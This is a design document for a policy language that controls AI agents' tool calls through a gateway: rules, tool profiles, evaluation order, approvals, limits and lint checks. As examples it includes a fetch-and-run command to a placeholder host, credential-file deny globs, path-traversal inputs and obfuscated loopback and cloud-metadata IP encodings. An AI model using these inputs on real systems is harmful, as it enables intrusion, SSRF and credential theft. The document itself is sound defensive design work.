# Policy Language

## Assumptions

1. **Policies live in git.** A bundle is a directory. Its version is the SHA-256 digest of its canonical content plus a human label. An activated bundle is immutable.
2. **No expressions in v1.** Conditions are structured matchers, not a scripting language. This keeps policies analyzable, lintable and deterministic. CEL is the candidate if an escape hatch proves necessary.
3. **Unknown keys are errors.** A typo must fail the bundle load, not silently widen or narrow a rule.
4. **The API version is `v1alpha1`** and will change before 1.0.
5. **Rules match normalized facts, not raw strings**, wherever a tool profile exists.
6. **Regular expressions are RE2, through a binding to the RE2 library.** Python's built-in `re` is a backtracking engine, so the policy package must not import it (a CI import check enforces this, like the other purity rules). That a maintained binding installs and behaves correctly on every supported platform is an assumption verified in Phase 0, not a fact yet. If it fails verification, the `regex` matcher is removed from the v1 grammar. It is never replaced by a backtracking engine.
7. **Only allow rules and grants grant.** Limits, response-phase rules and obligations can only restrict or transform. The engine tests this as an invariant.

## Concepts

| Term | Meaning |
|---|---|
| **Bundle** | The full set of policy files activated together |
| **Agent** | A principal: its roles, variables and tool grants. Credentials are not part of it |
| **ToolProfile** | Declares what a tool's arguments mean, so one call becomes typed accesses |
| **Access** | One thing a call would do: `tool.call`, `file.read`, `file.write`, `file.delete`, `file.list`, `command.exec`, `net.request` |
| **Fact** | A normalized attribute of an access, such as `path.canonical` or `url.host` |
| **Policy** | A named list of rules and limits |
| **Rule** | Effect, the actions it covers, and conditions on facts |
| **Limit** | A rate restriction. It can deny or escalate when exceeded and never allows |
| **Signal** | Output of a detector, usable in conditions |

### Why tool profiles exist

Policy that says "do not read `~/.ssh`" should hold for every tool that reads files, including one installed next month. Rules therefore match on accesses, and a profile maps each tool's arguments to accesses. A tool with no profile is **opaque**: it yields only a `tool.call` access and can be granted, denied or escalated as a whole.

## Bundle layout

```
policies/
  bundle.yaml        # name, label, required engine version, required detectors, bundle vars
  agents/            # kind: Agent
  profiles/          # kind: ToolProfile
  rules/             # kind: Policy
  tests/             # kind: PolicyTest
```

`bundle.yaml` can declare **bundle variables**, shared by every agent and rule:

```yaml
name: acme-coding
label: v3
vars:
  policy_dir: /srv/agentshield/policies   # where this bundle's source files are, as the upstream tools see the filesystem
```

`${policy_dir}` is how rules protect the policy files themselves (see `fs.deny-persistence` below). An agent `var` with the same name as a bundle variable is a lint error, so an agent definition cannot redefine it.

## Kinds

### Agent

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Agent
metadata:
  name: coder-1
spec:
  roles: [coding-agent]
  vars:
    workspace: /srv/workspaces/coder-1
  grants:
    - server: filesystem
      tools: ["*"]
    - server: fetch
      tools: [fetch]
    - server: shell
      tools: [run_command]
```

A grant makes a tool visible in `tools/list` and produces an allow for its `tool.call` access. Tools without a grant are invisible and denied with `tool.not_granted`.

An Agent holds who the agent is and what it may use. It holds no token or secret, and an unknown key is an error, so a bundle in git cannot carry one. Tokens live in the database. See [architecture.md](architecture.md#agent-identity).

### Tool names and namespacing

Several upstream servers can expose tools with the same name (`read_file` in a filesystem server and in a notes server). The gateway exposes every tool to the agent under a namespaced name, and grants and rules never use that name.

- **Server names** come from the gateway's upstream configuration. They match `[a-z][a-z0-9-]{0,31}` and never contain an underscore.
- **Exposed name** is `<server>__<tool>`, for example `filesystem__read_file`. The prefix is always present, even with one upstream, so adding a second upstream never renames an existing tool.
- **Resolution** splits the exposed name at the first `__`. This is unambiguous, because a server name has no underscore. An upstream tool called `a__b` on server `x` is exposed as `x__a__b` and resolves back to server `x`, tool `a__b`. An upstream cannot claim another server's namespace, because the gateway adds the prefix.
- **Grants, profiles, rules and events** use the pair (`server`, upstream tool name), exactly as the upstream reports it. `tools: ["*"]` means every tool of that one server. The exposed name appears only on the agent-facing wire and as `request.exposed_name` in events, so renaming or aliasing the wire format never changes policy.
- **Unresolved names.** A name that does not split into a configured server and a tool in the observed manifest is `tool.unknown`. A resolved tool without a grant is `tool.not_granted`. Both return the same generic message to the agent, so the difference is not an oracle for probing.
- **Names that cannot be exposed.** The exposed name must match `[A-Za-z0-9_-]` and be at most 64 characters, the tightest limit among common MCP clients (re-verified against real clients in Phase 0). A tool that does not fit is not exposed. It is not truncated or hashed, because a silent rename would break grants. The skip and its reason appear in `manifest.observed`.
- **Configuration check.** A grant that names a server missing from the upstream configuration fails bundle activation. `policy lint --upstreams <file>` performs the same check offline.

### ToolProfile

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: ToolProfile
metadata:
  name: filesystem
spec:
  server: filesystem
  tools:
    read_file:
      accesses:
        - action: file.read
          path: {arg: /path}              # JSON Pointer into the arguments
    write_file:
      accesses:
        - action: file.write
          path: {arg: /path}
    move_file:
      accesses:
        - {action: file.read,   path: {arg: /source}}
        - {action: file.delete, path: {arg: /source}}
        - {action: file.write,  path: {arg: /destination}}
---
apiVersion: agentshield.dev/v1alpha1
kind: ToolProfile
metadata:
  name: fetch
spec:
  server: fetch
  tools:
    fetch:
      labels: [reads_untrusted]
      accesses:
        - action: net.request
          url: {arg: /url}
          method: {const: GET}
      result:
        taint: [untrusted_content]        # set on the session when a result returns
---
apiVersion: agentshield.dev/v1alpha1
kind: ToolProfile
metadata:
  name: shell
spec:
  server: shell
  tools:
    run_command:
      labels: [exfil_capable, code_exec]
      accesses:
        - action: command.exec
          command: {arg: /command, shell: bash}
          cwd: {arg: /cwd, default: "${workspace}"}
```

A profile is security-relevant. A wrong profile (a path argument left undeclared) silently removes protection, so profiles are reviewed like rules and the linter flags string arguments in a tool's schema that no access covers.

The label `code_exec` marks a tool that runs arbitrary code. The linter uses it, see [Testing policies](#testing-policies).

### Policy

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: workspace-files
spec:
  applies_to:
    roles: [coding-agent]      # omitted means every agent
  mode: enforce                # optional. enforce (default) or monitor, for every rule and limit in this policy
  rules:
    - id: fs.read-workspace
      effect: allow
      action: [file.read, file.list]
      when:
        path: {within: "${workspace}"}
  limits: []                   # see "Limits"
```

Rule fields:

| Field | Required | Meaning |
|---|---|---|
| `id` | yes | Unique in the bundle, shared with limit ids. Appears in every decision |
| `effect` | yes in the request phase | `allow`, `deny` or `require_approval`. Response-phase rules follow [their own rules](#response-phase) |
| `action` | yes | One action or a list |
| `when` | no | Conditions, all must hold. Omitted means always, and the linter warns on an unconditional allow |
| `unless` | no | Conditions that exempt the access from this rule |
| `severity` | no | `info` to `critical`. Default `medium` for deny, `info` for allow |
| `reason` | no | Template for the human-readable reason |
| `agent_message` | no | What the agent is told. A generic message otherwise |
| `phase` | no | `request` (default) or `response` |
| `mode` | no | `enforce` (default) or `monitor`. See below |
| `approval` | for `require_approval` | Approvers, timeout, scope |
| `obligations` | no | `redact`, `taint` |

There is no `limit` field on a rule. A rule can grant, so rate restrictions live in their own construct that cannot. A `limit` key on a rule is an unknown key and fails the bundle load.

**Mode.** `mode: monitor` can be set on a rule, on a policy (`spec.mode`) and, outside the bundle, globally in gateway configuration. A rule is in monitor mode if any of the three says so. A monitor-mode `deny` or `require_approval` is evaluated, matched and recorded, but the gateway does not enforce it. This lets a new rule run against live traffic before it can block anything, while the rest of the bundle enforces. `mode: monitor` on an `allow` rule is a lint error. The effective mode is recorded on every rule reference and decision (see [decision-model.md](decision-model.md#field-rules)).

### Matchers

| Matcher | Applies to | Semantics |
|---|---|---|
| `equals`, `in` | any scalar | Exact comparison |
| `within` | path | Canonical path is the directory or below it. Not a string prefix |
| `glob`, `glob_any` | path | `**` crosses directories, `*` does not |
| `host` with `in` | URL | Exact host or `*.suffix`, compared on the normalized host. See [URL host normalization](#url-host-normalization) |
| `host_ip_in` | URL | The normalized host is an IP address inside one of the CIDR ranges |
| `scheme`, `port`, `method` | URL | Exact |
| `program`, `argv_prefix`, `flags_allowed` | command | Over the parsed command, see below |
| `regex` | string | RE2 syntax only, through the RE2 binding (assumption 6), so matching is linear time. Lookahead, lookbehind and backreferences are rejected by the linter |
| `has`, `none_of` | lists and label sets | Membership |
| `any`, `all`, `not` | conditions | Boolean composition |

Every access also carries `tool` (`server`, `name`, `labels`), `agent` (`name`, `roles`), `session` (`taint`) and `signals`.

## Evaluation

### Order of stages

1. **Authenticate** the agent and select the policies whose `applies_to` matches.
2. **Method gate.** Only allowed MCP methods continue.
3. **Grant check.** The exposed name must resolve to a (server, tool) that is granted to the agent and present in the **observed** manifest. In the MVP the gateway records each upstream's tool list as `manifest.observed` and checks presence only. A tool whose definition changed after it was first seen is still allowed, and the change is only recorded. From Phase 2 the check runs against a **pinned** manifest, and a changed definition blocks the tool with `manifest.changed`.
4. **Normalize.** Use the tool profile to build the list of accesses with facts. Any failure is a deny (`normalize.failed`).
5. **Detect.** Run detectors and collect signals.
6. **Match.** For each access, collect every rule whose action and conditions match and whose `unless` does not, and every limit that matches and is exceeded.
7. **Resolve** each access, then the call. This runs twice over the same inputs: a full pass that counts every rule (`effect`) and an enforcement pass that ignores restrictions in monitor mode (`enforced`).
8. **Apply obligations** of the rules that contributed to an allow. Obligations of monitor-mode rules are recorded and not applied.
9. **Record**, then enforce.

### Conflict resolution

Evaluation is **order-independent**. Rule order in a file and file order in a bundle never change a result.

For one access:

1. If any `deny` rule matches, or a limit that denies on exceed is exceeded, the verdict is `deny`.
2. Otherwise, if any `require_approval` rule matches, or a limit that escalates on exceed is exceeded, the verdict is `require_approval`.
3. Otherwise, if any `allow` rule matches, the verdict is `allow`.
4. Otherwise the verdict is `deny` (default deny).

For the call: the most restrictive verdict across all its accesses wins, `deny` over `require_approval` over `allow`.

Consequences worth knowing:

- **Allow must cover every access. Deny needs only one.** `mv a b` needs read and delete on `a` and write on `b`. A pipeline needs every command in it allowed.
- **A deny cannot be overridden by an allow.** Exceptions are written by narrowing the deny with `unless`, in the same rule, where a reviewer will see them.
- **Adding a deny rule can never turn a deny into an allow.** This monotonicity is a tested invariant of the engine.
- **A limit can only restrict.** It has no allow effect, so adding a limit never makes any decision more permissive, and a bundle with limits and no allow rules denies everything. Also a tested invariant.
- **An approved access counts as allowed.** Approval substitutes for a missing allow. It never overrides a deny, and no approval is requested when any access is denied.
- **Among several matching rules of the winning effect**, the deciding rule reported is chosen in this order: enforce-mode before monitor-mode, then highest severity, then lowest `id` alphabetically. This affects reporting only, and the first criterion keeps `mode` consistent with `enforced`.

Why not first-match, as firewalls do? Ordering mistakes are the classic firewall misconfiguration, and bundles are assembled from several files and teams. The cost of order independence is that exceptions to a deny must be explicit, which is a cost worth paying.

## Examples

### File access

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: workspace-files
spec:
  applies_to: {roles: [coding-agent]}
  rules:
    - id: fs.read-workspace
      effect: allow
      action: [file.read, file.list]
      when:
        path: {within: "${workspace}"}

    - id: fs.write-workspace
      effect: allow
      action: file.write
      when:
        path: {within: "${workspace}"}

    - id: fs.deny-secrets
      effect: deny
      severity: high
      action: [file.read, file.write, file.delete]
      when:
        path:
          glob_any: ["**/.env", "**/.env.*", "**/*.pem", "**/.ssh/**", "**/.aws/**"]
      unless:
        path: {glob: "**/.env.example"}
      reason: "Access to a credential file is denied."

    - id: fs.deny-persistence
      effect: deny
      severity: high
      action: [file.write, file.delete]
      when:
        any:
          - path: {glob_any: ["**/.git/hooks/**", "**/.mcp.json"]}
          - path: {within: "${policy_dir}"}
      reason: "Writes to files that run on the next commit, configure the agent, or define this policy are denied."

    - id: fs.approve-ci-config
      effect: require_approval
      severity: high
      action: [file.write, file.delete]
      when:
        path: {glob: "**/.github/workflows/**"}
      approval:
        approvers: [team:security]
        timeout: 10m
      reason: "CI workflows run with repository secrets. A human reviews each change."
```

**Why `${policy_dir}` and not `**/policies/**`.** A glob on the directory name denies every folder called `policies` in every project, including application code that has nothing to do with AgentShield, and it misses the real policy directory when that is named something else. `within: "${policy_dir}"` protects exactly the bundle's own files and nothing else. The variable comes from `bundle.yaml`, and the linter rejects a rule that uses it when the bundle does not define it.

**Why CI workflows need approval and hooks do not.** Editing a CI workflow is ordinary developer work, and a human reading the diff is a real control, so it is `require_approval`. A git hook or `.mcp.json` has no legitimate agent edit, and a hook runs on the developer's next commit with no CI review in between, so those stay `deny`. In the MVP `require_approval` is enforced as `deny`, so both behave the same until Phase 2.

Path normalization at the gateway is lexical: resolve `.` and `..`, expand `~`, apply `cwd`, normalize separators and case on case-insensitive platforms, reject NUL bytes and Windows device, stream and short-name forms. It does **not** resolve symlinks, because the gateway cannot see the upstream's filesystem. Until the Phase 3 executors exist, a symlink inside the workspace defeats `within`. Percent sequences in a file path are not decoded. A file server that decodes them is outside what Tier 1 can see.

A `..` at the root stays at the root, as on a real filesystem. Counting the `..` segments by hand is easy to get wrong, so the examples in these documents come from the fixtures below, and the fixtures were generated by a script that is independent of the normalizer.

**Path normalizer fixtures** (workspace `/srv/workspaces/coder-1`, `cwd` is the workspace for relative inputs):

| Raw input | Canonical | `within` workspace |
|---|---|---|
| `/srv/workspaces/coder-1/src/app.py` | `/srv/workspaces/coder-1/src/app.py` | yes |
| `/srv/workspaces/coder-1/../../../home/dev/.ssh/id_ed25519` | `/home/dev/.ssh/id_ed25519` | no |
| `/srv/workspaces/coder-1/../../../etc/passwd` | `/etc/passwd` | no |
| `/srv/workspaces/coder-1/../../etc/passwd` | `/srv/etc/passwd` | no |
| `/srv/workspaces/coder-1/../coder-2/notes.txt` | `/srv/workspaces/coder-2/notes.txt` | no |
| `/srv/workspaces/coder-10/x` | `/srv/workspaces/coder-10/x` | no (a string prefix test would say yes) |
| `/srv/../../../../etc/passwd` | `/etc/passwd` | no |
| `/srv/workspaces/coder-1//src/./app.py` | `/srv/workspaces/coder-1/src/app.py` | yes |
| `../../etc/passwd` | `/srv/etc/passwd` | no |
| `src/../README.md` | `/srv/workspaces/coder-1/README.md` | yes |
| `/srv/workspaces/coder-1/src/` | `/srv/workspaces/coder-1/src` | yes |
| `/srv/workspaces/coder-1/%2e%2e/etc/passwd` | unchanged (a directory literally named `%2e%2e`) | yes |
| `/srv/workspaces/coder-1/a..b/c` | unchanged (`a..b` is a name, not a traversal) | yes |
| any path containing a NUL byte | `normalize.failed` | not evaluated |

Rows 3 and 4 differ only in the number of `..` segments: two reach `/srv`, three reach `/`. All rows except the NUL row are computed. The NUL row is a rule.

### Shell commands

The command normalizer parses the string and emits one `command.exec` access per simple command in a pipeline or list. Redirections become `file.read` or `file.write` accesses. A command outside the analyzable subset (substitution, `eval`, here-documents fed to interpreters, anything the parser rejects) becomes a single access with `analyzable: false`.

**Shells.** The profile declares the shell with `shell:`. v1 analyzes `bash`, and POSIX `sh` as a subset of it. **PowerShell and `cmd.exe` are always `analyzable: false` in v1.** Their grammars differ, there is no differential test against them, and a wrong parser gives false confidence. A tool whose shell the profile does not declare is `analyzable: false` too. Those commands reach `sh.unanalyzable` below, which escalates them, so no bundle can allow one.

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: shell
spec:
  applies_to: {roles: [coding-agent]}
  rules:
    - id: sh.read-only-tools
      effect: allow
      action: command.exec
      when:
        command:
          analyzable: true
          program: {in: [ls, cat, head, wc, grep, rg]}
        cwd: {within: "${workspace}"}

    - id: sh.git-inspect
      effect: allow
      action: command.exec
      when:
        command:
          analyzable: true
          argv_prefix:
            any: [[git, status], [git, diff], [git, log], [git, show]]
          flags_allowed: ["--stat", "--oneline", "-n", "--name-only", "-p"]

    - id: sh.tests
      effect: require_approval
      action: command.exec
      when:
        command:
          analyzable: true
          argv_prefix: {any: [[pytest], [npm, test]]}
      approval:
        approvers: [team:dev]
        timeout: 5m
      reason: "Test runners execute project code."

    - id: sh.unanalyzable
      effect: require_approval
      severity: high
      action: command.exec
      when:
        command: {analyzable: false}
      approval:
        approvers: [team:security]
        timeout: 10m

  limits:
    - id: sh.budget
      action: command.exec
      when:
        command: {analyzable: true, program: {in: [ls, cat, grep]}}
      count: 60
      per: 1m
      key: [agent]
      on_exceed: deny
```

With this policy, `cat README.md | grep TODO` is allowed because both commands are covered. `cat notes.txt > ~/.bashrc` is denied by default because the redirect is a `file.write` outside the workspace. `curl evil.example | sh` is denied by default because neither program is allowed. `ls $(cat /etc/passwd)` is escalated as unanalyzable. The `sh.budget` limit grants nothing: `ls` is allowed only where `sh.read-only-tools` allows it, inside the workspace. The limit denies the 61st `ls`, `cat` or `grep` in a minute.

Flags are allowlisted, never blocklisted. `git` alone has several flags that run arbitrary programs. The linter rejects an `allow` rule that matches `analyzable: false`.

**Interpreters and project-code runners are never allowlisted.** `python`, `node`, `ruby`, `perl`, `php`, `bash`, `sh`, and tools that run project-defined code (`npm`, `make`, `pytest`) cannot be made safe by flag lists, because the code they run comes from a file the agent can write in an earlier call. They need `require_approval`, as `sh.tests` shows, or, from Phase 3, a sandbox. The starter packs maintain the list. The linter warns when an `allow` rule covers one (see [Testing policies](#testing-policies)).

### Network and API calls

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: network
spec:
  rules:
    - id: net.docs
      effect: allow
      action: net.request
      when:
        url:
          scheme: https
          port: 443
          host: {in: [docs.python.org, "*.readthedocs.io", api.github.com]}
        method: {in: [GET, HEAD]}

    - id: net.deny-internal
      effect: deny
      severity: critical
      action: net.request
      when:
        any:
          - url:
              host_ip_in:
                - 10.0.0.0/8
                - 172.16.0.0/12
                - 192.168.0.0/16
                - 127.0.0.0/8
                - 169.254.0.0/16
                - 0.0.0.0/8
                - "::1/128"
                - "::/128"
                - "fc00::/7"
                - "64:ff9b::/96"
          - url: {host: {in: [localhost, "*.internal", "*.local"]}}
      reason: "Requests to internal addresses are denied."

    - id: net.github-writes
      effect: require_approval
      action: net.request
      when:
        url: {scheme: https, host: {in: [api.github.com]}}
        method: {in: [POST, PUT, PATCH, DELETE]}
      approval:
        approvers: [team:dev]
        timeout: 10m
```

This is argument-level control. The gateway does not make the request, so it cannot follow redirects or check what a hostname resolves to. A host that resolves to `10.0.0.5` passes `net.deny-internal`. Enforcement of the real connection needs the Phase 3 egress proxy, which will reuse these same rules.

### URL host normalization

`net.deny-internal` is worthless if `http://2130706433/` is read as a DNS name instead of as `127.0.0.1`. HTTP clients and the C library resolve decimal, octal, hex and short forms of IPv4 addresses, so the normalizer must reach the same address they do, before any matcher runs.

Steps, in order:

1. **Parse the URL.** A failure is `normalize.failed`. The scheme is lowercased. Userinfo is dropped, so `http://docs.python.org@127.0.0.1/` has host `127.0.0.1`.
2. **Clean the host.** Percent-decode, apply IDNA (UTS 46) mapping, which also turns the ideographic full stop (`。`) into `.`, lowercase, and remove one trailing dot.
3. **Bracketed host.** It is IPv6. A zone id (`%eth0`) is `normalize.failed`. An IPv4-mapped address (`::ffff:0:0/96`) is replaced by the IPv4 address it embeds, in dotted or hex form, and matching continues as IPv4. Other embedded forms, NAT64 (`64:ff9b::/96`) and 6to4, are not unwrapped, so they are denied as ranges, as `net.deny-internal` does.
4. **A host whose last label is numeric** (decimal digits, or `0x` hex) is an IPv4 attempt and **must** parse as one, or the call is `normalize.failed`. It is never treated as a DNS name. The parser takes one to four dot-separated parts. Each part is decimal, octal (leading `0`) or hex (`0x`). Every part but the last must be at most 255, and the last fills the remaining bytes. The result is dotted decimal.
5. **Facts.** `url.host` is the dotted-decimal address, the compressed IPv6 address, or the lowercase name. `host_ip_in` evaluates the normalized address. `host: {in: [...]}` compares normalized forms on both sides, so a list entry `127.0.0.1` also matches `2130706433`.

**Host normalizer fixtures** (the "internal" column shows whether `net.deny-internal` matches):

| Input host | `url.host` | Internal |
|---|---|---|
| `2130706433` | `127.0.0.1` | yes |
| `0177.0.0.1` | `127.0.0.1` | yes |
| `0x7f.0.0.1` | `127.0.0.1` | yes |
| `0x7f000001` | `127.0.0.1` | yes |
| `017700000001` | `127.0.0.1` | yes |
| `127.1` | `127.0.0.1` | yes |
| `127。0。0。1` | `127.0.0.1` | yes |
| `[::ffff:127.0.0.1]` | `127.0.0.1` | yes |
| `[::ffff:7f00:1]` | `127.0.0.1` | yes |
| `[0:0:0:0:0:ffff:7f00:1]` | `127.0.0.1` | yes |
| `[::ffff:a00:5]` | `10.0.0.5` | yes |
| `[::ffff:10.0.0.5]` | `10.0.0.5` | yes |
| `0x0a000005` | `10.0.0.5` | yes |
| `10.1` | `10.0.0.1` | yes |
| `0300.0250.0.1` | `192.168.0.1` | yes |
| `3232235777` | `192.168.1.1` | yes |
| `2852039166` | `169.254.169.254` | yes |
| `0xA9FEA9FE` | `169.254.169.254` | yes |
| `0` | `0.0.0.0` | yes |
| `[::1]` | `::1` | yes |
| `[64:ff9b::7f00:1]` | `64:ff9b::7f00:1` (not unwrapped) | yes, by `64:ff9b::/96` |
| `LOCALHOST` | `localhost` | yes, by name |
| `localhost.` | `localhost` | yes, by name |
| `Docs.Python.ORG.` | `docs.python.org` | no |
| `1.2.3.4.5` | `normalize.failed` (five parts) | not evaluated |
| `256.1.1.1` | `normalize.failed` (part above 255) | not evaluated |
| `09.0.0.1` | `normalize.failed` (`9` is not an octal digit) | not evaluated |
| `12345678901` | `normalize.failed` (above 2^32) | not evaluated |
| `[fe80::1%eth0]` | `normalize.failed` (zone id) | not evaluated |

The rows above the `normalize.failed` group were computed by a script independent of the normalizer. The zone-id row is a rule of this document. A normalizer is not done until every row passes.

### Human approval

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: Policy
metadata:
  name: approvals
spec:
  rules:
    - id: fs.approve-deletes
      effect: require_approval
      action: file.delete
      when:
        path: {within: "${workspace}"}
      approval:
        approvers: [team:platform]
        timeout: 10m
        scope: once
      reason: "Deletions need a human."

    - id: taint.exfil-after-untrusted
      effect: require_approval
      severity: high
      action: tool.call
      when:
        session: {taint: {has: untrusted_content}}
        tool: {labels: {has: exfil_capable}}
      approval:
        approvers: [team:security]
        timeout: 10m
      reason: "This session has read untrusted content and is now calling a tool that can send data out."
```

Approval semantics:

- An approval is bound to the `arguments_digest` of one call. Changed arguments need a new approval.
- `scope: once` is the only scope in v1. "Approve similar calls for this session" is an open question, because "similar" is where the attack will hide.
- A timeout always resolves to deny. There is no `on_timeout: allow`.
- The approver sees normalized facts (canonical path, parsed command, parsed URL) next to the raw arguments.
- An agent can never be an approver.

## Response phase

The response phase runs after a call was forwarded, that is, after the request phase enforced an allow. It has different defaults from the request phase, and the difference is deliberate.

1. **The default is allow.** There is no default deny in the response phase. The request phase already decided that the call may run, so with no matching response rule the result passes unchanged, and the decision records `policy.response_default_allow`.
2. **Only explicit rules act.** A response-phase rule (`phase: response`) can do exactly three things: withhold the result, redact parts of it, or taint the session. Nothing else changes a result.
3. **Withhold is `effect: deny`.** The agent gets a tool error, and the outcome is `result_withheld`.
4. **Redact and taint are obligations.** A rule that only redacts or taints has no `effect` key. It means "pass through, with these obligations". The linter requires at least one obligation on such a rule, because without one it does nothing. A response-phase `effect: allow` is a lint error, since it would read like a grant, and `require_approval` is not available in the response phase in v1 (holding a result for human release is an open question).
5. **Resolution.** If any matching rule withholds, the result is withheld. Otherwise the obligations of every matching rule apply. Redactions and taints are unions, so the order of rules does not matter. Otherwise the result passes.
6. **Rules can only reduce.** A response-phase rule cannot grant anything. It also cannot undo a request-phase deny, which never reaches the response phase.
7. **Inputs.** A response rule sees the same facts as a request rule (tool, agent, session taint) plus signals computed on the result. A profile's `result.taint` behaves as an unconditional taint obligation.
8. **Failure.** If a detector the bundle marks as required is unavailable, the result is withheld (`detector.unavailable`).
9. **What withholding cannot do.** The upstream already executed the call. A withheld result hides the output from the agent and does not undo a write, a send or a delete. Response rules are about what the agent learns.

```yaml
- id: out.redact-secrets
  phase: response
  action: tool.call
  when:
    signals: {secrets: {found: true}}
  obligations:
    - redact: secrets

- id: out.withhold-private-keys
  phase: response
  effect: deny
  severity: high
  action: tool.call
  when:
    signals: {secrets: {kind: {in: [private_key]}}}
  reason: "A result that contains a private key is withheld."
  agent_message: "The result was withheld by policy."
```

The first rule has no `effect`, so a secret found in a result is redacted and the rest of the result passes. The second withholds the whole result. If both match, the withhold wins. The finding fields available under `signals` are defined by each detector.

Response-phase rules ship in Phase 2. In the MVP the response phase runs, records its default decision, and applies the secret scrubbing to what is stored, but no response rule redacts or withholds.

## Limits

A limit restricts how often something happens. It is a separate construct from a rule, because a rate limit that could also allow would let a limit written for protection grant access that no rule granted. That was the flaw in attaching `limit` to an allow rule: the example granted `ls`, `cat` and `grep` everywhere, with no `cwd` restriction.

```yaml
limits:
  - id: sh.budget
    action: command.exec
    when:
      command: {analyzable: true, program: {in: [ls, cat, grep]}}
    count: 60
    per: 1m
    key: [agent]
    on_exceed: deny
```

| Field | Required | Meaning |
|---|---|---|
| `id` | yes | Unique, in the same namespace as rule ids |
| `action`, `when`, `unless` | `action` yes | Which accesses are counted and limited. Same matchers as rules |
| `count`, `per` | yes | At most `count` matching accesses per window of length `per` |
| `key` | yes | What a separate counter is kept for: `agent`, `session`, `server`, `tool`, any combination |
| `on_exceed` | no | `deny` (default) or `require_approval`. There is no `allow` |
| `severity`, `reason`, `agent_message`, `mode` | no | As for rules |

- **What a limit does.** If the counter for this limit and key already holds `count` or more within the window, the access gets the `on_exceed` verdict with `policy.rate_limited`. Otherwise the limit contributes nothing, not even an allow. In conflict resolution it counts as a deny or approval rule, so it can never make a decision more permissive.
- **What is counted.** Every matching access in a decided call, whether or not the call was finally allowed. Counting attempts keeps the counter a pure function of recorded events, independent of the limit's own outcomes. The decision records the increment as an obligation of kind `count`, and `context.counters` records the value the engine read. Replay recomputes counters from the replayed stream.
- **Concurrency.** Counters are read when the call is decided. Calls decided at the same moment can overshoot by the number of calls in flight.
- **Where counters live.** In Redis as a cache, derived from the event store, which is authoritative. If Redis is down, the gateway recomputes the counter from the event store using an index over the recorded `count` obligations. If that read fails or exceeds a small time budget, calls that match a limit are denied with `limit.unavailable`, and calls matching no limit are not affected. Failing closed only for limited calls keeps a Redis outage from taking down the whole gateway. See [architecture.md](architecture.md#failure-behaviour).
- **Staging.** The grammar and the engine's treatment of limits are frozen and tested in Phase 0, with counters passed in through `context`. The counter store ships in Phase 2.

## Testing policies

```yaml
apiVersion: agentshield.dev/v1alpha1
kind: PolicyTest
metadata:
  name: workspace-files
spec:
  agent: coder-1
  cases:
    - name: reads inside the workspace are allowed
      call:
        server: filesystem
        tool: read_file
        arguments: {path: /srv/workspaces/coder-1/src/app.py}
      expect: {effect: allow, rule: fs.read-workspace}

    - name: traversal out of the workspace is denied
      call:
        server: filesystem
        tool: read_file
        arguments: {path: /srv/workspaces/coder-1/../../../etc/passwd}   # canonical: /etc/passwd
      expect: {effect: deny, reason_code: policy.default_deny}

    - name: tainted session needs approval to run a shell command
      session: {taint: [untrusted_content]}
      call:
        server: shell
        tool: run_command
        arguments: {command: "ls"}
      expect: {effect: require_approval, rule: taint.exfil-after-untrusted}
```

A `PolicyTest` names the call by (`server`, `tool`), the same pair policy uses, and not by the exposed name.

`agentshield policy test` runs these with the same engine the gateway uses. The path and host normalizers have their own fixture files, with the tables above as their content, and they are not `PolicyTest` cases.

`agentshield policy lint` **rejects**, at minimum:

- duplicate ids, counting rules and limits together
- unknown keys or facts, including `limit` on a rule
- non-RE2 regexes
- allow rules on unanalyzable commands
- `require_approval` without approvers
- `mode: monitor` on an allow rule
- response-phase rules with `effect: allow`, with `require_approval`, or with no effect and no obligation
- variables that no agent or bundle defines, and an agent var that shadows a bundle var
- a grant that names a server missing from the upstream configuration, when `--upstreams` is given
- tools whose exposed name cannot be built (characters or length)

It **warns** on:

- unconditional allows
- rules no test exercises
- tool arguments no profile covers
- `mode: enforce` that is ineffective because the policy or the gateway is in monitor mode
- **code execution without approval or sandbox**, in two forms. A grant for a tool whose profile labels it `code_exec`, when no `require_approval` rule covers its `tool.call`. And, once command analysis exists, an `allow` rule that covers an interpreter or project-code runner. Opaque tools without a `code_exec` label are invisible to this check, so the label is part of the profile's review.

`--strict` turns every warning into an error. The MVP default is to warn, so a first bundle loads and the problem is visible. Bundles meant for production run with `--strict` in CI.

## Rollout

A candidate bundle can be evaluated in **shadow** next to the active one. Its results are stored in `decision.shadow` and never enforced. Combined with replay over recorded sessions, this gives two ways to see what a change would do before it is active. Per-rule and per-policy `mode: monitor` is the third: it puts a single new rule on live traffic while the rest of the bundle enforces.

## Known weaknesses and open questions

1. **Profiles are a maintenance burden.** Every upstream tool needs one to get more than whole-tool control. Shipping profiles for popular MCP servers is part of the product, not a side task.
2. **Session taint is coarse.** One web fetch taints the whole session, which may produce approval fatigue. Decay or scoping is unresolved.
3. **Is deny-overrides too rigid for large organisations?** If teams start writing long `unless` lists, a small number of explicit priority tiers may be needed.
4. **Variables.** Only agent `vars` and bundle `vars` are substituted today. Per-session variables (a workspace per task) are likely needed.
5. **Should this be Cedar instead?** Cedar has formal semantics and analysis tools. Our typed accesses would map onto it. Revisit before `v1beta1`.
6. **Can a response rule hold a result for human release?** It would need its own protocol answer, because the call is already complete upstream.
7. **Tools that cannot be exposed.** Skipping a tool whose name does not fit client limits is safe and may be annoying. An explicit alias in the grant is the likely answer if it matters in practice.
